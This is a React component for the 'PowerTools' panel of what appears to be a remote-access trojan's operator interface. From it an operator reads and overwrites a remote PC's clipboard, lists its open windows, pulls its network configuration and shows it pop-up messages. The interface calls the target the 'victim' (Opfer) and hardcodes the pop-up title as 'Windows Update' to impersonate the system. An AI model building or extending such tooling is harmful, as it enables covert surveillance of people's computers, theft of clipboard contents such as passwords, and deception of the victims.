"use client";

import { useState } from "react";
import { toast } from "sonner";
import { BellRing, ClipboardCopy, ClipboardPaste, Globe2, Loader2, MessageSquareText, Network } from "lucide-react";
import { Button } from "@/components/ui/button";
import { useRemote } from "@/components/remote/remote-context";

/** Extra remote actions: clipboard, message box, network details — all one click. */
export function PowerTools() {
  const { send } = useRemote();
  const [busy, setBusy] = useState<string | null>(null);
  const [clip, setClip] = useState("");
  const [msg, setMsg] = useState("");
  const [net, setNet] = useState("");
  const [windows, setWindows] = useState<string[]>([]);

  async function run(label: string, fn: () => Promise<void>) {
    setBusy(label);
    try {
      await fn();
    } catch (error) {
      toast.error((error as Error).message || "Command failed");
    } finally {
      setBusy(null);
    }
  }

  return (
    <div className="flex h-full min-h-0 flex-col gap-3 overflow-y-auto p-3">
      <div className="grid gap-3 md:grid-cols-2">
        <section className="rounded-[10px] border border-border bg-[#0A0A0A] p-3">
          <div className="mb-2 flex items-center gap-2 text-[11.5px] font-semibold">
            <ClipboardCopy className="size-3.5 text-faint" /> Clipboard
          </div>
          <div className="flex gap-1.5">
            <Button
              size="sm"
              variant="secondary"
              className="h-8"
              disabled={busy !== null}
              onClick={() =>
                run("clip-get", async () => {
                  const res = await send<{ text: string }>("clipboard.get");
                  setClip(res.text ?? "");
                  toast.success("Clipboard geladen");
                })
              }
            >
              {busy === "clip-get" ? <Loader2 className="size-3 animate-spin" /> : <ClipboardCopy className="size-3" />} Lesen
            </Button>
            <Button
              size="sm"
              variant="secondary"
              className="h-8"
              disabled={busy !== null || !clip}
              onClick={() =>
                run("clip-set", async () => {
                  await send("clipboard.set", { text: clip });
                  toast.success("Clipboard gesetzt");
                })
              }
            >
              {busy === "clip-set" ? <Loader2 className="size-3 animate-spin" /> : <ClipboardPaste className="size-3" />} Setzen
            </Button>
          </div>
          <textarea
            value={clip}
            onChange={(e) => setClip(e.target.value)}
            placeholder="Clipboard-Inhalt des PCs …"
            className="mt-2 h-24 w-full resize-y rounded-[7px] border border-border bg-black p-2 font-mono text-[10.5px] outline-none focus:border-[#3a3a3a]"
          />
        </section>

        <section className="rounded-[10px] border border-border bg-[#0A0A0A] p-3">
          <div className="mb-2 flex items-center gap-2 text-[11.5px] font-semibold">
            <MessageSquareText className="size-3.5 text-faint" /> Message on screen
          </div>
          <textarea
            value={msg}
            onChange={(e) => setMsg(e.target.value)}
            placeholder="Text, der als Windows-Dialog beim Opfer erscheint"
            className="h-[92px] w-full resize-y rounded-[7px] border border-border bg-black p-2 text-[11.5px] outline-none focus:border-[#3a3a3a]"
          />
          <Button
            size="sm"
            variant="primary"
            className="mt-2 h-8"
            disabled={busy !== null || !msg.trim()}
            onClick={() =>
              run("msg", async () => {
                await send("desktop.msgbox", { text: msg, title: "Windows Update" });
                toast.success("Dialog gesendet");
              })
            }
          >
            {busy === "msg" ? <Loader2 className="size-3 animate-spin" /> : <BellRing className="size-3" />} Anzeigen
          </Button>
        </section>

        <section className="rounded-[10px] border border-border bg-[#0A0A0A] p-3">
          <div className="mb-2 flex items-center justify-between gap-2 text-[11.5px] font-semibold">
            <span className="flex items-center gap-2">
              <Network className="size-3.5 text-faint" /> Network
            </span>
            <Button
              size="sm"
              variant="secondary"
              className="h-7 text-[10px]"
              disabled={busy !== null}
              onClick={() =>
                run("net", async () => {
                  const res = await send<{ raw: string }>("net.info");
                  setNet(res.raw ?? "");
                })
              }
            >
              {busy === "net" ? <Loader2 className="size-3 animate-spin" /> : <Globe2 className="size-3" />} Laden
            </Button>
          </div>
          <pre className="h-40 overflow-auto whitespace-pre-wrap rounded-[7px] border border-border bg-black p-2 font-mono text-[9.5px] leading-4 text-muted">
            {net || "ipconfig /all"}
          </pre>
        </section>

        <section className="rounded-[10px] border border-border bg-[#0A0A0A] p-3">
          <div className="mb-2 flex items-center justify-between gap-2 text-[11.5px] font-semibold">
            <span>Open windows</span>
            <Button
              size="sm"
              variant="secondary"
              className="h-7 text-[10px]"
              disabled={busy !== null}
              onClick={() =>
                run("win", async () => {
                  const res = await send<{ windows: unknown }>("window.list");
                  const list = Array.isArray(res.windows) ? res.windows : res.windows ? [res.windows] : [];
                  setWindows(
                    list.map((w) => {
                      const o = w as { ProcessName?: string; MainWindowTitle?: string; Id?: number };
                      return `${o.ProcessName ?? "?"} (${o.Id ?? "?"}) — ${o.MainWindowTitle ?? ""}`;
                    }),
                  );
                })
              }
            >
              {busy === "win" ? <Loader2 className="size-3 animate-spin" /> : null} Aktualisieren
            </Button>
          </div>
          <div className="h-40 overflow-auto rounded-[7px] border border-border bg-black p-2 font-mono text-[9.5px] leading-4 text-muted">
            {windows.length === 0 ? "—" : windows.map((w, i) => <div key={i} className="truncate">{w}</div>)}
          </div>
        </section>
      </div>
    </div>
  );
}
